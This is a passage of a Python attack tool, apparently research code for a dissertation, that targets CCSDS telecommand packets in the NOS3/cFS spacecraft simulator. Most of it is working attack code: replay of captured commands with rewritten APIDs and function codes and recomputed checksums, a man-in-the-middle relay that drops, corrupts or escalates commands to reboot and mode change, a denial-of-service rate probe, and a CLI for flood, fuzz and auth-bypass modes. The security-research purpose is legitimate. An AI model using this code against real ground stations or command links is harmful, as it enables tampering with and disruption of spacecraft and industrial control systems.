        (stale) sequence count, demonstrating the lack of replay protection.

        Optional field overrides (``modify_apid``, ``modify_fc``) simulate a
        man-in-the-middle modification of the captured packet — injecting a
        different command function code into an otherwise authentic-looking packet.
        """
        if not capture_file.exists():
            logging.error("Capture file not found: %s", capture_file)
            return

        logging.info("=== Capture Replay Attack: %s (×%d, delay=%.2fs) ===",
                     capture_file.name, replay_count, replay_delay)

        packets: list[dict] = []
        with open(capture_file, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                try:
                    d = json.loads(line)
                except json.JSONDecodeError:
                    continue
                # Skip summary records
                if "_summary" in d or "raw_hex" not in d:
                    continue
                # Only replay CMD packets
                if d.get("pkt_type", "CMD") != "CMD":
                    continue
                packets.append(d)

        if not packets:
            logging.warning("No CMD packets found in capture file")
            return

        logging.info("Loaded %d captured CMD packets from %s",
                     len(packets), capture_file)

        for rnd in range(replay_count):
            for i, cap in enumerate(packets):
                # Reconstruct raw bytes from the hex string
                try:
                    raw = bytes(int(b, 16) for b in cap["raw_hex"].split())
                except ValueError:
                    logging.warning("Skipping malformed hex in capture record %d", i)
                    continue

                # Optional field modification — change APID and/or FC in-place
                if (modify_apid is not None or modify_fc is not None) and len(raw) >= 8:
                    raw_ba = bytearray(raw)
                    if modify_apid is not None:
                        # Overwrite APID in word0 (keep version/type/sec-hdr bits)
                        word0 = struct.unpack_from(">H", raw_ba, 0)[0]
                        word0 = (word0 & 0xF800) | (modify_apid & 0x07FF)
                        struct.pack_into(">H", raw_ba, 0, word0)
                    if modify_fc is not None:
                        raw_ba[6] = modify_fc & 0x7F
                    # Recompute XOR checksum over all bytes except checksum byte
                    cs = 0xFF
                    for j, b in enumerate(raw_ba):
                        if j == 7:
                            continue
                        cs ^= b
                    raw_ba[7] = cs & 0xFF
                    raw = bytes(raw_ba)

                orig_apid = cap.get("apid", 0)
                orig_seq  = cap.get("seq_count", 0)
                orig_fc   = cap.get("function_code", 0)
                notes = (
                    f"capture_replay round {rnd+1}/{replay_count} pkt {i+1}/{len(packets)}; "
                    f"orig_apid=0x{orig_apid:04X} orig_seq={orig_seq} orig_fc={orig_fc}; "
                    f"stale_seq=True"
                )
                if modify_apid is not None or modify_fc is not None:
                    notes += f"; MitM-modified: apid={modify_apid} fc={modify_fc}"

                result = AttackResult(
                    timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                    mode=AttackMode.CAPTURE_REPLAY.value,
                    target_command=cap.get("fc_name", "captured"),
                    apid=orig_apid if modify_apid is None else (modify_apid or orig_apid),
                    function_code=orig_fc if modify_fc is None else (modify_fc or orig_fc),
                    packet_hex=" ".join(f"{b:02X}" for b in raw),
                    packet_size=len(raw),
                    frame_hex="",
                    frame_size=0,
                    crc16=0,
                    transmitted=False,
                    stride_category="Repudiation",
                    notes=notes,
                )

                if self.dry_run:
                    logging.debug("[DRY-RUN] CAPTURE-REPLAY: %s",
                                  " ".join(f"{b:02X}" for b in raw))
                else:
                    try:
                        self._sock.sendto(raw, (self.host, self.port))
                        result.transmitted = True
                        logging.info(
                            "[SENT] capture-replay %d bytes → %s:%d | APID=0x%04X FC=%d SEQ=%d",
                            len(raw), self.host, self.port, orig_apid, orig_fc, orig_seq,
                        )
                    except OSError as exc:
                        result.notes += f"; send error: {exc}"

                self.logger.record(result)
                time.sleep(replay_delay)

    def mitm_attack(
        self,
        listen_port: int = DEFAULT_CMD_PORT,
        forward_port: int = DEFAULT_CMD_PORT,
        forward_host: str = DEFAULT_CMD_HOST,
        duration_s: float = 30.0,
        corrupt_rate: float = 0.1,
        drop_rate:    float = 0.05,
        target_apid:  Optional[int] = None,
    ) -> None:
        """
        Man-in-the-middle attack on the CCSDS command path.

        The injector binds to ``listen_port`` (same port cFS listens on,
        using SO_REUSEADDR/SO_REUSEPORT), receives every CCSDS command packet
        sent by COSMOS, logs and dissects it, and optionally:

          • **drops** the packet (simulates a relay node removing a command)
          • **corrupts** the checksum byte (simulates bit-flip / injection attack)
          • **replaces** the function code with a higher-privilege one
          • **forwards** the (possibly modified) packet to the real cFS port

        The MitM node sits between COSMOS (client) and cFS (server).
        In NOS3, this is achievable because all components share localhost.

        STRIDE: Tampering, Denial of Service, Elevation of Privilege.
        MITRE ATT&CK for ICS: T0830 (Adversary-in-the-Middle).
        """
        logging.info(
            "=== MitM Attack: listen=%d forward=%s:%d duration=%.0fs corrupt=%.0f%% drop=%.0f%% ===",
            listen_port, forward_host, forward_port,
            duration_s, corrupt_rate * 100, drop_rate * 100,
        )

        mitm_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        mitm_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            mitm_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
        except AttributeError:
            pass

        fwd_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

        if not self.dry_run:
            try:
                mitm_sock.bind((self.host, listen_port))
                mitm_sock.settimeout(0.5)
                logging.info("[MitM] Listening on %s:%d", self.host, listen_port)
            except OSError as exc:
                logging.error("[MitM] Cannot bind: %s", exc)
                mitm_sock.close()
                fwd_sock.close()
                return
        else:
            logging.info("[MitM] DRY-RUN — generating synthetic intercept events")

        t_start = time.monotonic()
        intercepted = dropped = corrupted = modified = forwarded = 0

        def _intercept_packet(raw: bytes, src: tuple) -> tuple[bytes, str]:
            """Apply MitM transformations and return (modified_raw, action)."""
            nonlocal corrupted, modified, dropped

            # Target APID filter: only transform packets for the specified APID
            if target_apid is not None and len(raw) >= 2:
                word0 = struct.unpack_from(">H", raw, 0)[0]
                pkt_apid = word0 & 0x07FF
                if pkt_apid != target_apid:
                    return raw, "forward_untouched"

            # Probabilistic drop
            if random.random() < drop_rate:
                dropped += 1
                return raw, "drop"

            raw_ba = bytearray(raw)

            # Probabilistic checksum corruption
            if random.random() < corrupt_rate and len(raw_ba) >= 8:
                raw_ba[7] ^= 0xFF   # Flip all bits in checksum byte
                corrupted += 1
                return bytes(raw_ba), "corrupt_checksum"

            # Probabilistic FC escalation: change FC to reboot (2) or mode_change (3)
            escalate_rate = 0.05
            if random.random() < escalate_rate and len(raw_ba) >= 8:
                orig_fc  = raw_ba[6] & 0x7F
                new_fc   = random.choice([2, 3])   # reboot or mode_change
                raw_ba[6] = new_fc & 0x7F
                # Recompute checksum
                cs = 0xFF
                for j, b in enumerate(raw_ba):
                    if j == 7:
                        continue
                    cs ^= b
                raw_ba[7] = cs & 0xFF
                modified += 1
                logging.info("[MitM] FC escalation: %d → %d", orig_fc, new_fc)
                return bytes(raw_ba), f"fc_escalate {orig_fc}→{new_fc}"

            return bytes(raw_ba), "forward"

        # In dry-run mode, generate synthetic intercept events
        def _dry_run_loop() -> None:
            nonlocal intercepted
            apids = [0x1880, 0x1882, 0x1890]
            fcs   = [0, 3, 4]
            step  = 0
            while (time.monotonic() - t_start) < duration_s:
                apid = apids[step % len(apids)]
                fc   = fcs[step % len(fcs)]
                pkt  = self.build_packet("noop", force_apid=apid, force_fc=fc)
                raw  = pkt.to_bytes()
                modified_raw, action = _intercept_packet(raw, ("synthetic", 0))
                intercepted += 1
                result = AttackResult(
                    timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                    mode=AttackMode.MITM.value,
                    target_command=f"intercepted_apid_0x{apid:04X}",
                    apid=apid, function_code=fc,
                    packet_hex=" ".join(f"{b:02X}" for b in raw),
                    packet_size=len(raw),
                    frame_hex="", frame_size=0, crc16=0,
                    transmitted=action not in ("drop",),
                    stride_category="Tampering",
                    notes=f"[DRY-RUN MitM] action={action} src=synthetic",
                )
                self.logger.record(result)
                step += 1
                time.sleep(0.5)

        if self.dry_run:
            _dry_run_loop()
        else:
            while (time.monotonic() - t_start) < duration_s:
                try:
                    raw, addr = mitm_sock.recvfrom(65535)
                except socket.timeout:
                    continue

                intercepted += 1
                modified_raw, action = _intercept_packet(raw, addr)

                if action == "drop":
                    logging.info("[MitM] DROPPED packet from %s:%d (%d bytes)",
                                 addr[0], addr[1], len(raw))
                else:
                    try:
                        fwd_sock.sendto(modified_raw, (forward_host, forward_port))
                        forwarded += 1
                        if action != "forward_untouched":
                            logging.info("[MitM] action=%s %d bytes → %s:%d",
                                         action, len(modified_raw), forward_host, forward_port)
                    except OSError as exc:
                        logging.warning("[MitM] Forward failed: %s", exc)

                result = AttackResult(
                    timestamp=datetime.now(timezone.utc).isoformat() + "Z",
                    mode=AttackMode.MITM.value,
                    target_command=f"intercepted_from_{addr[0]}:{addr[1]}",
                    apid=struct.unpack_from(">H", raw, 0)[0] & 0x07FF if len(raw) >= 2 else 0,
                    function_code=raw[6] & 0x7F if len(raw) >= 7 else 0,
                    packet_hex=" ".join(f"{b:02X}" for b in raw),
                    packet_size=len(raw),
                    frame_hex="", frame_size=0, crc16=0,
                    transmitted=action != "drop",
                    stride_category="Tampering",
                    notes=f"MitM action={action} src={addr[0]}:{addr[1]}",
                )
                self.logger.record(result)

        mitm_sock.close()
        fwd_sock.close()
        logging.info(
            "[MitM] Complete: intercepted=%d dropped=%d corrupted=%d "
            "modified=%d forwarded=%d",
            intercepted, dropped, corrupted, modified, forwarded,
        )

    def rate_limit_probe(
        self,
        cmd_name:    str   = "noop",
        start_rate:  float = 1.0,
        max_rate:    float = 200.0,
        step_factor: float = 2.0,
        step_pkts:   int   = 20,
        ramp_delay:  float = 2.0,
    ) -> dict:
        """
        Empirically probe the CCSDS command-pipeline throughput limit.

        Sends batches of ``step_pkts`` packets at progressively doubling rates
        (``start_rate`` → ``max_rate`` pps), measures actual acceptance via
        response-packet counting, and identifies the packet-per-second rate at
        which the cFS command pipeline begins dropping packets.

        Results are logged as structured events and returned as a dict suitable
        for the dissertation evaluation tables.

        STRIDE: Denial of Service.
        MITRE ATT&CK for ICS: T0814 (Denial of Service).
        """
        logging.info(
            "=== Rate-Limit Probe: %s, %.0f → %.0f pps (×%.1f per step, %d pkts/step) ===",
            cmd_name, start_rate, max_rate, step_factor, step_pkts,
        )
        results: dict = {"steps": [], "saturation_pps": None, "max_measured_pps": 0.0}

        rate = start_rate
        while rate <= max_rate:
            delay = 1.0 / rate
            sent = accepted = 0
            t0 = time.monotonic()

            for _ in range(step_pkts):
                pkt = self.build_packet(cmd_name)
                res = self._send(pkt, stride="Denial of Service")
                res.mode = AttackMode.RATE_LIMIT_PROBE.value
                res.target_command = cmd_name
                res.notes = f"rate_probe at {rate:.1f} pps"
                self.logger.record(res)
                sent += 1
                if res.response_received:
                    accepted += 1
                time.sleep(delay)

            elapsed = time.monotonic() - t0
            measured_pps = sent / max(elapsed, 0.001)
            accept_rate  = 100.0 * accepted / max(sent, 1)
            drop_rate_pct = 100.0 - accept_rate

            step_result = {
                "target_pps":   round(rate, 1),
                "measured_pps": round(measured_pps, 1),
                "sent":         sent,
                "accepted":     accepted,
                "accept_rate_pct": round(accept_rate, 1),
                "drop_rate_pct":   round(drop_rate_pct, 1),
            }
            results["steps"].append(step_result)
            results["max_measured_pps"] = max(results["max_measured_pps"], measured_pps)

            logging.info(
                "  Rate %.1f pps → sent=%d accepted=%d (%.1f%% accept, %.1f%% drop)",
                rate, sent, accepted, accept_rate, drop_rate_pct,
            )

            # Mark saturation point: first step where drop rate > 10%
            # (in dry-run mode, accept=0 so saturation is never measured)
            if not self.dry_run and drop_rate_pct > 10.0 and results["saturation_pps"] is None:
                results["saturation_pps"] = round(rate, 1)
                logging.info("  *** SATURATION DETECTED at %.1f pps ***", rate)

            rate = min(rate * step_factor, max_rate + 1)
            if rate > max_rate and rate != start_rate:
                break
            time.sleep(ramp_delay)

        # Log final summary event
        summary_result = AttackResult(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode=AttackMode.RATE_LIMIT_PROBE.value,
            target_command=cmd_name,
            apid=self.apids.get(cmd_name, 0x1880),
            function_code=self.fncodes.get(cmd_name, 0),
            packet_hex="", packet_size=0, frame_hex="", frame_size=0, crc16=0,
            transmitted=not self.dry_run,
            stride_category="Denial of Service",
            notes=(
                f"rate_probe complete: saturation={results['saturation_pps']} pps "
                f"max_measured={results['max_measured_pps']:.1f} pps "
                f"steps={len(results['steps'])}"
            ),
        )
        self.logger.record(summary_result)

        print("\n" + "=" * 62)
        print("RATE-LIMIT PROBE RESULTS")
        print("=" * 62)
        print(f"  {'Target pps':>12} {'Meas pps':>10} {'Sent':>6} {'Accept%':>9} {'Drop%':>7}")
        print("  " + "-" * 48)
        for s in results["steps"]:
            sat = " ← SATURATION" if s["drop_rate_pct"] > 10 else ""
            print(f"  {s['target_pps']:>12.1f} {s['measured_pps']:>10.1f} "
                  f"{s['sent']:>6} {s['accept_rate_pct']:>8.1f}% "
                  f"{s['drop_rate_pct']:>6.1f}%{sat}")
        print("=" * 62)
        if results["saturation_pps"]:
            print(f"  Saturation threshold: {results['saturation_pps']} pps")
        else:
            print("  No saturation detected in this rate range")
            print("  (dry-run: enable --live to measure actual pipeline drops)")
        print("=" * 62 + "\n")

        return results

    # ---- lifecycle ----

    def close(self) -> None:
        self.logger.close()
        if self._sock:
            self._sock.close()


# ---------------------------------------------------------------------------
# Configuration loader
# ---------------------------------------------------------------------------

def load_config(config_path: str) -> dict:
    """Load attack configuration from YAML file."""
    if yaml is None:
        logging.warning("PyYAML not installed — cannot load config file. Using defaults.")
        return {}
    path = Path(config_path)
    if not path.exists():
        logging.warning("Config file not found: %s — using defaults", config_path)
        return {}
    with open(path, "r", encoding="utf-8") as f:
        cfg = yaml.safe_load(f) or {}
    logging.info("Loaded configuration from %s", config_path)
    return cfg


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="CCSDS Telecommand Injection Attack — NOS3 Simulation",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--mode", type=str, default="single",
                    choices=[m.value for m in AttackMode],
                    help="Attack mode (default: single)")
    p.add_argument("--target-cmd", type=str, default="noop",
                    help="Target command name (default: noop)")
    p.add_argument("--host", type=str, default=DEFAULT_CMD_HOST,
                    help="NOS3 command-ingest host")
    p.add_argument("--port", type=int, default=DEFAULT_CMD_PORT,
                    help="NOS3 command-ingest UDP port")
    p.add_argument("--count", type=int, default=100,
                    help="Number of packets for flood/fuzz modes")
    p.add_argument("--delay", type=float, default=0.01,
                    help="Inter-packet delay in seconds (flood mode)")
    p.add_argument("--replay-delay", type=float, default=0.5,
                    help="Delay between replayed packets (default: 0.5s)")
    p.add_argument("--seq-rate", type=float, default=0.001,
                    help="Inter-packet delay for seq_exhaust mode (seconds)")
    p.add_argument("--seq-log-stride", type=int, default=512,
                    help="Log every N-th packet in seq_exhaust mode (default: 512)")
    p.add_argument("--apid-start", type=lambda x: int(x, 0), default=0x1800,
                    help="Start of APID scan range (hex or int, default: 0x1800)")
    p.add_argument("--apid-end", type=lambda x: int(x, 0), default=0x19FF,
                    help="End of APID scan range (hex or int, default: 0x19FF)")
    p.add_argument("--transfer-frame", action="store_true",
                    help="Wrap packets in CCSDS TC Transfer Frame (with CRC-16)")
    p.add_argument("--sdls", action="store_true",
                    help="Simulate CCSDS SDLS security header (SPI prepended to payload)")
    # --- capture_replay / MitM options ---
    p.add_argument("--capture-file", type=str, default=None,
                    help="Path to ccsds-sniffer.py JSONL capture file (capture_replay/mitm modes)")
    p.add_argument("--modify-apid", type=lambda x: int(x, 0), default=None,
                    help="Override APID when replaying captured packets (hex or int)")
    p.add_argument("--modify-fc", type=int, default=None,
                    help="Override function code when replaying captured packets")
    p.add_argument("--mitm-listen-port", type=int, default=DEFAULT_CMD_PORT,
                    help="Port to listen on in MitM mode (default: 5010)")
    p.add_argument("--mitm-forward-port", type=int, default=DEFAULT_CMD_PORT,
                    help="Port to forward intercepted packets to (default: 5010)")
    p.add_argument("--mitm-corrupt-rate", type=float, default=0.1,
                    help="Probability of corrupting each intercepted packet (default: 0.10)")
    p.add_argument("--mitm-drop-rate", type=float, default=0.05,
                    help="Probability of dropping each intercepted packet (default: 0.05)")
    p.add_argument("--mitm-duration", type=float, default=30.0,
                    help="MitM attack duration in seconds (default: 30)")
    p.add_argument("--mitm-target-apid", type=lambda x: int(x, 0), default=None,
                    help="Only transform packets with this APID (default: all)")
    # --- rate_limit_probe options ---
    p.add_argument("--probe-start-rate", type=float, default=1.0,
                    help="Starting packet rate for rate_limit_probe (pps, default: 1.0)")
    p.add_argument("--probe-max-rate", type=float, default=200.0,
                    help="Maximum packet rate for rate_limit_probe (pps, default: 200)")
    p.add_argument("--probe-step-pkts", type=int, default=20,
                    help="Packets per rate step in rate_limit_probe (default: 20)")
    # --- general ---
    p.add_argument("--config", type=str, default=None,
                    help="Path to YAML config file")
    p.add_argument("--dry-run", action="store_true",
                    help="Build packets but do not transmit")
    p.add_argument("--log-dir", type=str, default=None,
                    help="Directory for attack logs")
    p.add_argument("--output-format", type=str, default="jsonl",
                    choices=["jsonl", "csv"],
                    help="Log output format (default: jsonl)")
    p.add_argument("-v", "--verbose", action="store_true",
                    help="Enable debug-level logging")
    return p.parse_args()


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    args = parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format=LOG_FMT,
        datefmt=LOG_DATE,
    )

    cfg = {}
    if args.config:
        cfg = load_config(args.config)

    tc_cfg  = cfg.get("telecommand_injection", {})
    net_cfg = cfg.get("nos3_network", {})
    mit_cfg = cfg.get("mitigations", {})

    host    = net_cfg.get("cmd_host", args.host)
    port    = net_cfg.get("cmd_port", args.port)
    log_dir = Path(args.log_dir or tc_cfg.get("log_dir", "../logs"))

    apids    = tc_cfg.get("apids", None)
    fncodes  = tc_cfg.get("function_codes", None)
    hmac_key_hex = tc_cfg.get("hmac_key", None)
    hmac_key = bytes.fromhex(hmac_key_hex) if hmac_key_hex else None

    injector = TelecommandInjector(
        host=host,
        port=port,
        apids=apids,
        fncodes=fncodes,
        dry_run=args.dry_run,
        log_dir=log_dir,
        hmac_key=hmac_key,
        use_transfer_frame=args.transfer_frame,
        sdls_mode=args.sdls,
        output_format=args.output_format,
        mitigations=mit_cfg,
    )

    logging.info("=" * 60)
    logging.info("CCSDS TELECOMMAND INJECTION ATTACK SIMULATION")
    logging.info("Target        : %s:%d", host, port)
    logging.info("Mode          : %s", args.mode)
    logging.info("Dry-run       : %s", args.dry_run)
    logging.info("TC Frame      : %s (CRC-16/CCITT)", args.transfer_frame)
    logging.info("SDLS mode     : %s", args.sdls)
    logging.info("Output format : %s", args.output_format)
    logging.info("Mitigations   : %s", injector.mitigation_enabled)
    logging.info("=" * 60)

    try:
        if args.mode == AttackMode.MULTI_STAGE.value:
            injector.multi_command_inject()
        elif args.mode == AttackMode.SINGLE.value:
            injector.single_inject(args.target_cmd)
        elif args.mode == AttackMode.FLOOD.value:
            injector.flood_attack(args.target_cmd, args.count, args.delay)
        elif args.mode == AttackMode.FUZZ.value:
            injector.fuzz_attack(args.count)
        elif args.mode == AttackMode.REPLAY.value:
            injector.replay_attack(args.target_cmd, args.count, args.replay_delay)
        elif args.mode == AttackMode.AUTH_BYPASS.value:
            injector.auth_bypass_attack(args.target_cmd)
        elif args.mode == AttackMode.SEQ_EXHAUST.value:
            injector.seq_exhaust_attack(args.target_cmd, args.seq_rate, args.seq_log_stride)
        elif args.mode == AttackMode.APID_SCAN.value:
            live = injector.apid_scan(args.apid_start, args.apid_end)
            if live:
                logging.info("Live APIDs: %s", [f"0x{a:04X}" for a in live])
        # ---- New powerful modes ----
        elif args.mode == AttackMode.CAPTURE_REPLAY.value:
            if not args.capture_file:
                logging.error("--capture-file is required for capture_replay mode")
                sys.exit(1)
            injector.capture_replay_attack(
                capture_file=Path(args.capture_file),
                replay_count=args.count,
                replay_delay=args.replay_delay,
                modify_apid=args.modify_apid,
                modify_fc=args.modify_fc,
            )
        elif args.mode == AttackMode.MITM.value:
            injector.mitm_attack(
                listen_port=args.mitm_listen_port,
                forward_port=args.mitm_forward_port,
                forward_host=host,
                duration_s=args.mitm_duration,
                corrupt_rate=args.mitm_corrupt_rate,
                drop_rate=args.mitm_drop_rate,
                target_apid=args.mitm_target_apid,
            )
        elif args.mode == AttackMode.RATE_LIMIT_PROBE.value:
            injector.rate_limit_probe(
                cmd_name=args.target_cmd,
                start_rate=args.probe_start_rate,
                max_rate=args.probe_max_rate,
                step_pkts=args.probe_step_pkts,
            )
    except KeyboardInterrupt:
        logging.info("Attack interrupted by user")
    finally:
        injector.close()


if __name__ == "__main__":
    main()